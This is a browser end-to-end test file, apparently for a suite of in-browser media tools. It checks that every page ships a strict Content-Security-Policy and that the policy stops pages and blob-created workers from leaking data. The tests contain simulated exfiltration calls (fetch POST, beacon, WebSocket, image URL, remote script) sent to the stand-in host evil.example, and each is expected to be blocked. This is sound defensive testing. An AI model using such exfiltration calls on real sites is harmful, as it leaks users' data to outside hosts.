// Content-Security-Policy: the pages ship a strict policy, the browser really blocks data exfiltration (page AND worker), and the
// three tools still work under it. GitHub Pages cannot send HTTP headers, so this is a <meta> policy; workers only inherit it
// when created from a blob: URL (assets/lib/worker.js), which these tests verify.
import { test, before, after, afterEach } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { start, openPage, OUT } from '../e2e/helpers.mjs';
import { mockSource } from '../mocks/transformers-mock.mjs';
import { captionFixtures } from './fixtures.mjs';
import { upscalerFixtures } from './upscaler-fixtures.mjs';
import { buildScenes } from './remover-scenes.mjs';

const ROOT = fileURLToPath(new URL('../..', import.meta.url));
const CDN = 'https://cdn.jsdelivr.net/npm/@huggingface/transformers@3.5.1';
let ctx, cap, up, scenes;
before(async () => { cap = captionFixtures(); up = upscalerFixtures(); scenes = await buildScenes(); ctx = await start({ cdn: false, profile: join(OUT, 'profile-csp') }); await ctx.context.route(CDN + '**', (r) => r.fulfill({ contentType: 'text/javascript', headers: { 'access-control-allow-origin': '*' }, body: mockSource({}) })); });
after(() => ctx?.close());
afterEach(async () => { for (const p of ctx.context.pages()) await p.close().catch(() => {}); });
const PAGES = ['credits/index.html', 'index.html', 'captions/index.html', 'upscaler/index.html', 'fps-booster/index.html', 'remover/index.html', 'audio-to-text/index.html', 'face-blur/index.html', 'video-face-blur/index.html', 'video-background-remover/index.html', 'video-background-blur/index.html', 'auto-reframe/index.html', 'video-noise-remover/index.html', 'silence-remover/index.html', 'video-license-plate-blur/index.html', 'subtitle-translator/index.html', 'noise-remover/index.html', 'speech-extractor/index.html', 'speech-enhancer/index.html', 'diagnostics/index.html', 'privacy/index.html'];

test('every page ships a strict CSP: no unsafe-inline, no unsafe-eval, no wildcard hosts except the model host', () => {
  for (const f of PAGES) {
    const html = readFileSync(join(ROOT, 'dist', f), 'utf8'), m = /http-equiv="Content-Security-Policy" content="([^"]+)"/.exec(html);
    assert.ok(m, `${f} has no CSP`); const csp = m[1];
    assert.doesNotMatch(csp, /'unsafe-inline'|'unsafe-eval'/, f); assert.match(csp, /default-src 'self'/); assert.match(csp, /object-src 'none'/); assert.match(csp, /base-uri 'none'/);
    const hosts = [...csp.matchAll(/https:\/\/(\*\.)?[a-z.]+/g)].map((x) => x[0]);
    for (const h of hosts) assert.ok(/jsdelivr|huggingface\.co|hf\.co/.test(h), `${f}: unexpected host ${h}`);
    assert.doesNotMatch(html, /<style|<script(?![^>]*(?:src=|type="application\/ld\+json"))|\son\w+=|\sstyle=/i, `${f}: inline code/style would be blocked (JSON-LD data blocks are fine: they are not code)`);
  }
});

const attempts = async (page) => page.evaluate(async () => {
  const violations = []; document.addEventListener('securitypolicyviolation', (e) => violations.push(e.violatedDirective.split(' ')[0]));
  const r = {};
  r.fetchPost = await fetch('https://evil.example/steal', { method: 'POST', body: 'secret' }).then(() => 'ALLOWED', () => 'blocked');
  r.fetchGet = await fetch('https://evil.example/steal?x=1').then(() => 'ALLOWED', () => 'blocked');
  r.beacon = navigator.sendBeacon('https://evil.example/b', 'secret') ? 'sent?' : 'blocked';
  r.websocket = await new Promise((ok) => { try { const w = new WebSocket('wss://evil.example/'); w.onerror = () => ok('blocked'); w.onopen = () => ok('ALLOWED'); setTimeout(() => ok('blocked(timeout)'), 2500); } catch { ok('blocked'); } });
  r.image = await new Promise((ok) => { const i = new Image(); i.onerror = () => ok('blocked'); i.onload = () => ok('ALLOWED'); i.src = 'https://evil.example/p.png?d=secret'; setTimeout(() => ok('blocked(timeout)'), 2500); });
  r.script = await new Promise((ok) => { const s = document.createElement('script'); s.src = 'https://evil.example/x.js'; s.onerror = () => ok('blocked'); s.onload = () => ok('ALLOWED'); document.head.append(s); setTimeout(() => ok('blocked(timeout)'), 2500); });
  r.inline = (() => { try { return (0, eval)('1+1') === 2 ? 'ALLOWED' : 'blocked'; } catch { return 'blocked'; } })();
  await new Promise((r2) => setTimeout(r2, 300)); r.violations = [...new Set(violations)].sort();
  return r;
});
for (const p of ['captions', 'upscaler', 'remover']) {
  test(`CSP blocks exfiltration from the page [${p}]: fetch, beacon, WebSocket, image, remote script, eval`, async (t) => {
    const { page } = await openPage(ctx, `/${p}/`); const r = await attempts(page);
    t.diagnostic(JSON.stringify(r));
    for (const k of ['fetchPost', 'fetchGet', 'websocket', 'image', 'script', 'inline']) assert.ok(String(r[k]).startsWith('blocked'), `${k}: ${r[k]}`);
    assert.ok(r.violations.includes('connect-src') && r.violations.includes('img-src') && r.violations.includes('script-src'), `violations seen: ${r.violations}`);
  });
}

async function probeWorker(page, how) {
  await page.route('**/assets/workers/csp-probe.js', (r) => r.fulfill({ contentType: 'text/javascript', body: `
    const violations = []; self.addEventListener('securitypolicyviolation', (e) => violations.push(e.violatedDirective.split(' ')[0]));
    const res = await fetch('https://evil.example/steal', { method: 'POST', body: 'secret' }).then(() => 'ALLOWED', () => 'blocked');
    await new Promise((r) => setTimeout(r, 200)); postMessage({ res, violations });` }));
  return page.evaluate(async (how) => {
    const { createWorker } = await import('/assets/lib/worker.js'); const url = new URL('/assets/workers/csp-probe.js', location.href);
    const w = how === 'blob' ? createWorker(url) : new Worker(url, { type: 'module' });
    return new Promise((ok, no) => { w.onmessage = (e) => ok(e.data); w.onerror = (e) => no(new Error(e.message)); setTimeout(() => no(new Error('timeout')), 10000); });
  }, how);
}
test('a worker created with createWorker() INHERITS the policy: its fetch to a third party is blocked by CSP', async (t) => {
  const { page } = await openPage(ctx, '/remover/'); const r = await probeWorker(page, 'blob');
  t.diagnostic(JSON.stringify(r)); assert.equal(r.res, 'blocked'); assert.ok(r.violations.includes('connect-src'), `violations ${r.violations}`);
});
test('LIMITATION (why the helper exists): a worker loaded straight from a URL is NOT covered by the page\'s meta policy', async (t) => {
  const { page } = await openPage(ctx, '/remover/'); const r = await probeWorker(page, 'plain');
  t.diagnostic(`plain worker: ${JSON.stringify(r)} (no CSP violation = unprotected; the request then only fails because this sandbox has no route to evil.example)`);
  assert.deepEqual(r.violations, [], 'a plain worker unexpectedly got the page policy; the blob wrapper may no longer be needed');
});

test('captions, remover and upscaler still work end to end under the policy (no violations reported)', async () => {
  for (const [p, run] of [['captions', async (pg) => { await pg.setInputFiles('#file', cap.mp4); await pg.waitForSelector('#app[data-phase="ready"]', { timeout: 60_000 }); }],
    ['remover', async (pg) => { await pg.setInputFiles('#file', scenes.find((s) => s.name === 'two').file); await pg.waitForSelector('#app[data-phase="ready"]', { timeout: 60_000 }); const b = await pg.locator('#view').boundingBox(); await pg.mouse.click(b.x + b.width * 0.27, b.y + b.height * 0.69); await pg.waitForSelector('#summary:not(:empty)'); const [d] = await Promise.all([pg.waitForEvent('download'), pg.click('#save')]); await d.path(); }],
    ['upscaler', async (pg) => { await pg.setInputFiles('#file', up.fps24); await pg.waitForSelector('#app[data-phase="done"]', { timeout: 120_000 }); const [d] = await Promise.all([pg.waitForEvent('download'), pg.click('#save')]); await d.path(); }]]) {
    const { page, errors } = await openPage(ctx, `/${p}/`); const viol = []; await page.exposeFunction('__viol', (v) => viol.push(v));
    await page.evaluate(() => document.addEventListener('securitypolicyviolation', (e) => window.__viol(e.violatedDirective + ' ' + e.blockedURI)));
    await run(page);
    assert.deepEqual(viol, [], `${p}: CSP violations ${viol}`); assert.deepEqual(errors.filter((e) => /Content Security Policy|Refused to/i.test(e)), [], `${p}: CSP console errors`);
  }
});
